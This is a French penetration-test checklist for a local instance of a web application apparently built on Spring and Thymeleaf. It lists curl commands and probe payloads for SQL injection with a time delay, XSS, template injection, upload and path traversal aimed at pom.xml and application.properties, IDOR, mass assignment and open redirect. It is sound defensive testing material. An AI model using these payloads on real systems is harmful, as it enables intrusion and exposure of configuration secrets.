# Charges de test inoffensives (instance locale uniquement)

Base : `B=https://localhost:8443` ; toujours `curl -sk -b jar -c jar`.

## Session et CSRF
```bash
# Récupérer jeton CSRF + se connecter
curl -sk -c jar "$B/login" | grep -o 'name="_csrf" value="[^"]*"'
curl -sk -b jar -c jar -X POST "$B/login" --data-urlencode "username=USER" --data-urlencode "password=PASS" --data-urlencode "_csrf=TOKEN" -o /dev/null -w '%{http_code} %{redirect_url}\n'
```
- POST sensible **sans** `_csrf` → attendu 403.

## Contrôle d'accès
- Rejouer chaque route avec : aucun cookie, utilisateur simple, ORGANISATEUR, ADMIN.
- Variantes de contournement de motif : `/x/edit/`, `/X/Edit`, `/x/y/edit`, `/x/edit;jsessionid=a`, `/x/delete/1` en GET puis POST, `/%2e%2e/festival/`.
- IDOR : remplacer l'`id` par celui d'un autre utilisateur (profil, préférences dashboard, alerte).
- Mass assignment : ajouter `role.id=1`, `roles=1`, `actif=true`, `id=1` au POST du profil / de l'inscription.

## Injection SQL / JPQL (détection seulement)
`'` · `1'--` · `1 OR 1=1` · `name,1` (paramètre de tri) · `(SELECT 1)` · `1;SELECT pg_sleep(2)--` (un seul essai, temps court).
Signes : erreur 500 avec message SQL, différence de nombre de résultats, délai.

## XSS
Dans les champs texte (nom de groupe, description, alerte, nom de scène, profil) :
`<script>alert(1)</script>` · `"><img src=x onerror=alert(1)>` · `javascript:alert(1)` (champs URL) · `{{7*7}}` · `[[${7*7}]]` · `__${7*7}__::.x` (SSTI Thymeleaf : chercher `49` dans la réponse).

## Upload
- Fichier texte renommé `test.pdf`, `test.png` avec Content-Type falsifié.
- `test.svg` contenant `<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>` → servi en `image/svg+xml` inline ?
- `test.html`, `test.jsp`, double extension `test.pdf.html`.
- Nom de fichier : `../../test.txt`, `..%2f..%2ftest.txt`, `....//test.txt` (dans `filename=` du multipart).
- Taille > `max-file-size` → message d'erreur propre ?

## Path traversal en lecture
`/uploads/..%2f..%2fpom.xml` · `/parametres/uploads/..%2fapplication.properties` · `/scenes/uploads/%2e%2e/%2e%2e/pom.xml`.

## Open redirect
Paramètres `redirect`, `next`, `url`, `retour`, `Referer` réutilisé : `https://example.org`, `//example.org`.

## En-têtes
```bash
curl -skI "$B/login"
```
Vérifier : `Strict-Transport-Security`, `Content-Security-Policy`, `X-Content-Type-Options`, `X-Frame-Options`, cookie `JSESSIONID; Secure; HttpOnly; SameSite`.
